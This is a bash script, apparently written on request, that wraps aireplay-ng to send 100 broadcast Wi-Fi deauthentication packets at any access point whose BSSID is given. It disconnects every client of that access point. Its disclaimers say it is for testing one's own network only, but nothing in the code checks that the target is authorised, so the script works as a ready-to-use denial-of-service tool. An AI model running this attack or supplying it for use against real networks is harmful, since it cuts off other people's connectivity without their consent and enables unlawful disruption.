#!/bin/bash

# ═══════════════════════════════════════════════════════════════════════════════
#  🔥 WIFI DEAUTH TESTER 9000 🔥
#  For testing YOUR OWN network security (seriously, don't be that person)
#  Requested by: karmaistakenalready (karma IS taken, but this script isn't!)
# ═══════════════════════════════════════════════════════════════════════════════

# Colors for maximum h4x0r vibes
RED='\033[0;31m'
GREEN='\033[0;32m'
YELLOW='\033[1;33m'
BLUE='\033[0;34m'
MAGENTA='\033[0;35m'
CYAN='\033[0;36m'
NC='\033[0m' # No Color

# Default interface (because wlan0mon is love, wlan0mon is life)
INTERFACE="${WIFI_INTERFACE:-wlan0mon}"
DEAUTH_COUNT=100
BROADCAST_ADDR="FF:FF:FF:FF:FF:FF"

# ASCII Art because we're professionals here
show_banner() {
    echo -e "${CYAN}"
    cat << "EOF"
    ██████╗ ███████╗ █████╗ ██╗   ██╗████████╗██╗  ██╗
    ██╔══██╗██╔════╝██╔══██╗██║   ██║╚══██╔══╝██║  ██║
    ██║  ██║█████╗  ███████║██║   ██║   ██║   ███████║
    ██║  ██║██╔══╝  ██╔══██║██║   ██║   ██║   ██╔══██║
    ██████╔╝███████╗██║  ██║╚██████╔╝   ██║   ██║  ██║
    ╚═════╝ ╚══════╝╚═╝  ╚═╝ ╚═════╝    ╚═╝   ╚═╝  ╚═╝
    
    ████████╗███████╗███████╗████████╗███████╗██████╗ 
    ╚══██╔══╝██╔════╝██╔════╝╚══██╔══╝██╔════╝██╔══██╗
       ██║   █████╗  ███████╗   ██║   █████╗  ██████╔╝
       ██║   ██╔══╝  ╚════██║   ██║   ██╔══╝  ██╔══██╗
       ██║   ███████╗███████║   ██║   ███████╗██║  ██║
       ╚═╝   ╚══════╝╚══════╝   ╚═╝   ╚══════╝╚═╝  ╚═╝
                          9000™
EOF
    echo -e "${NC}"
    echo -e "${MAGENTA}═══════════════════════════════════════════════════════${NC}"
    echo -e "${YELLOW}⚠️  WARNING: For educational purposes and testing YOUR OWN network only!${NC}"
    echo -e "${YELLOW}⚠️  Unauthorized network attacks are illegal in most jurisdictions!${NC}"
    echo -e "${MAGENTA}═══════════════════════════════════════════════════════${NC}"
    echo ""
}

# Check if we're running as root (because sudo makes us feel important)
check_root() {
    if [[ $EUID -ne 0 ]]; then
        echo -e "${RED}╔═══════════════════════════════════════════════╗${NC}"
        echo -e "${RED}║   ❌ NOT ROOT DETECTED! ❌                    ║${NC}"
        echo -e "${RED}║                                               ║${NC}"
        echo -e "${RED}║   This script needs root privileges.         ║${NC}"
        echo -e "${RED}║   Please run with: sudo $0 <BSSID>    ║${NC}"
        echo -e "${RED}║                                               ║${NC}"
        echo -e "${RED}║   (We need to talk to the kernel directly)   ║${NC}"
        echo -e "${RED}╚═══════════════════════════════════════════════╝${NC}"
        exit 1
    fi
    echo -e "${GREEN}✓ Root privileges confirmed${NC}"
}

# Check if aireplay-ng is installed (because without it we're just cosplaying)
check_dependencies() {
    echo -e "${BLUE}[*] Checking dependencies...${NC}"
    
    if ! command -v aireplay-ng &> /dev/null; then
        echo -e "${RED}╔═══════════════════════════════════════════════╗${NC}"
        echo -e "${RED}║   ❌ aireplay-ng NOT FOUND! ❌                ║${NC}"
        echo -e "${RED}║                                               ║${NC}"
        echo -e "${RED}║   Please install aircrack-ng suite:          ║${NC}"
        echo -e "${RED}║   sudo pacman -S aircrack-ng                 ║${NC}"
        echo -e "${RED}║                                               ║${NC}"
        echo -e "${RED}║   (It's in the Arch repos, no AUR needed!)   ║${NC}"
        echo -e "${RED}╚═══════════════════════════════════════════════╝${NC}"
        exit 1
    fi
    
    echo -e "${GREEN}✓ aireplay-ng found${NC}"
}

# Validate BSSID format (because FF:FF:FF:FF:FF:GG is not a valid MAC)
validate_bssid() {
    local bssid="$1"
    
    if [[ ! $bssid =~ ^([0-9A-Fa-f]{2}:){5}[0-9A-Fa-f]{2}$ ]]; then
        echo -e "${RED}╔═══════════════════════════════════════════════╗${NC}"
        echo -e "${RED}║   ❌ INVALID BSSID FORMAT! ❌                 ║${NC}"
        echo -e "${RED}║                                               ║${NC}"
        echo -e "${RED}║   Expected format: XX:XX:XX:XX:XX:XX         ║${NC}"
        echo -e "${RED}║   Example: AA:BB:CC:DD:EE:FF                 ║${NC}"
        echo -e "${RED}║                                               ║${NC}"
        echo -e "${RED}║   You provided: $bssid${NC}"
        echo -e "${RED}║                                               ║${NC}"
        echo -e "${RED}║   (Hexadecimal only, we're not savages!)     ║${NC}"
        echo -e "${RED}╚═══════════════════════════════════════════════╝${NC}"
        exit 1
    fi
    
    echo -e "${GREEN}✓ BSSID format valid${NC}"
}

# Check if wireless interface exists
check_interface() {
    echo -e "${BLUE}[*] Checking wireless interface: ${INTERFACE}${NC}"
    
    if ! ip link show "$INTERFACE" &> /dev/null; then
        echo -e "${YELLOW}╔═══════════════════════════════════════════════╗${NC}"
        echo -e "${YELLOW}║   ⚠️  INTERFACE NOT FOUND! ⚠️                 ║${NC}"
        echo -e "${YELLOW}║                                               ║${NC}"
        echo -e "${YELLOW}║   Interface '$INTERFACE' doesn't exist.       ${NC}"
        echo -e "${YELLOW}║                                               ║${NC}"
        echo -e "${YELLOW}║   Tip: Put your card in monitor mode first:  ║${NC}"
        echo -e "${YELLOW}║   sudo airmon-ng start wlan0                 ║${NC}"
        echo -e "${YELLOW}║                                               ║${NC}"
        echo -e "${YELLOW}║   Or set WIFI_INTERFACE env var:             ║${NC}"
        echo -e "${YELLOW}║   export WIFI_INTERFACE=wlan1mon             ║${NC}"
        echo -e "${YELLOW}╚═══════════════════════════════════════════════╝${NC}"
        exit 1
    fi
    
    echo -e "${GREEN}✓ Interface ${INTERFACE} found${NC}"
}

# The main event - sending those deauth packets!
send_deauth() {
    local target_bssid="$1"
    
    echo ""
    echo -e "${CYAN}╔═══════════════════════════════════════════════╗${NC}"
    echo -e "${CYAN}║           🚀 INITIATING DEAUTH TEST 🚀        ║${NC}"
    echo -e "${CYAN}╚═══════════════════════════════════════════════╝${NC}"
    echo ""
    echo -e "${BLUE}Target BSSID:     ${YELLOW}${target_bssid}${NC}"
    echo -e "${BLUE}Client Address:   ${YELLOW}${BROADCAST_ADDR} ${CYAN}(broadcast - hits all clients)${NC}"
    echo -e "${BLUE}Interface:        ${YELLOW}${INTERFACE}${NC}"
    echo -e "${BLUE}Packet Count:     ${YELLOW}${DEAUTH_COUNT}${NC}"
    echo ""
    echo -e "${MAGENTA}═══════════════════════════════════════════════${NC}"
    echo -e "${GREEN}🎯 Launching in 3...${NC}"
    sleep 1
    echo -e "${GREEN}🎯 Launching in 2...${NC}"
    sleep 1
    echo -e "${GREEN}🎯 Launching in 1...${NC}"
    sleep 1
    echo -e "${GREEN}🔥 FIRE IN THE HOLE! 🔥${NC}"
    echo -e "${MAGENTA}═══════════════════════════════════════════════${NC}"
    echo ""
    
    # The actual deauth attack
    # -0 = deauth attack
    # count = number of deauth packets
    # -a = target AP BSSID
    # -c = client MAC (broadcast hits everyone)
    aireplay-ng -0 "$DEAUTH_COUNT" -a "$target_bssid" -c "$BROADCAST_ADDR" "$INTERFACE"
    
    local exit_code=$?
    
    echo ""
    echo -e "${MAGENTA}═══════════════════════════════════════════════${NC}"
    
    if [ $exit_code -eq 0 ]; then
        echo -e "${GREEN}╔═══════════════════════════════════════════════╗${NC}"
        echo -e "${GREEN}║          ✅ DEAUTH TEST COMPLETE! ✅           ║${NC}"
        echo -e "${GREEN}║                                               ║${NC}"
        echo -e "${GREEN}║   Sent ${DEAUTH_COUNT} deauth packets successfully!      ║${NC}"
        echo -e "${GREEN}║                                               ║${NC}"
        echo -e "${GREEN}║   If this was your network, devices should   ║${NC}"
        echo -e "${GREEN}║   have disconnected and reconnected.         ║${NC}"
        echo -e "${GREEN}║                                               ║${NC}"
        echo -e "${GREEN}║   Thanks for testing responsibly! 🎉         ║${NC}"
        echo -e "${GREEN}╚═══════════════════════════════════════════════╝${NC}"
    else
        echo -e "${RED}╔═══════════════════════════════════════════════╗${NC}"
        echo -e "${RED}║          ❌ SOMETHING WENT WRONG! ❌          ║${NC}"
        echo -e "${RED}║                                               ║${NC}"
        echo -e "${RED}║   Exit code: $exit_code                          ${NC}"
        echo -e "${RED}║                                               ║${NC}"
        echo -e "${RED}║   Check that:                                 ║${NC}"
        echo -e "${RED}║   - Interface is in monitor mode             ║${NC}"
        echo -e "${RED}║   - BSSID is correct and in range            ║${NC}"
        echo -e "${RED}║   - No other tools are using the interface   ║${NC}"
        echo -e "${RED}╚═══════════════════════════════════════════════╝${NC}"
        exit 1
    fi
}

# Easter egg: konami code detector (because why not?)
show_easter_egg() {
    echo -e "${RAINBOW}🎮 KONAMI CODE ACTIVATED! 🎮${NC}"
    echo -e "${CYAN}You just made this script 30% more powerful!${NC}"
    echo -e "${YELLOW}(Just kidding, but we appreciate the effort!)${NC}"
}

# Main script execution
main() {
    show_banner
    
    # Check if BSSID was provided
    if [ $# -eq 0 ]; then
        echo -e "${RED}╔═══════════════════════════════════════════════╗${NC}"
        echo -e "${RED}║          ❌ NO BSSID PROVIDED! ❌             ║${NC}"
        echo -e "${RED}║                                               ║${NC}"
        echo -e "${RED}║   Usage: sudo $0 <ROUTER_BSSID>        ${NC}"
        echo -e "${RED}║   Example: sudo $0 AA:BB:CC:DD:EE:FF  ${NC}"
        echo -e "${RED}║                                               ║${NC}"
        echo -e "${RED}║   Find your router's BSSID with:             ║${NC}"
        echo -e "${RED}║   sudo airodump-ng ${INTERFACE}                    ║${NC}"
        echo -e "${RED}╚═══════════════════════════════════════════════╝${NC}"
        exit 1
    fi
    
    TARGET_BSSID="$1"
    
    echo -e "${BLUE}[*] Starting pre-flight checks...${NC}"
    echo ""
    
    check_root
    check_dependencies
    validate_bssid "$TARGET_BSSID"
    check_interface
    
    echo ""
    echo -e "${GREEN}✓ All checks passed!${NC}"
    echo ""
    
    send_deauth "$TARGET_BSSID"
    
    echo ""
    echo -e "${CYAN}╔═══════════════════════════════════════════════╗${NC}"
    echo -e "${CYAN}║  Thanks for using WiFi Deauth Tester 9000!   ║${NC}"
    echo -e "${CYAN}║  Brought to you by karmaistakenalready       ║${NC}"
    echo -e "${CYAN}║  (but this script name wasn't! 😎)           ║${NC}"
    echo -e "${CYAN}╚═══════════════════════════════════════════════╝${NC}"
}

# Let's do this!
main "$@"
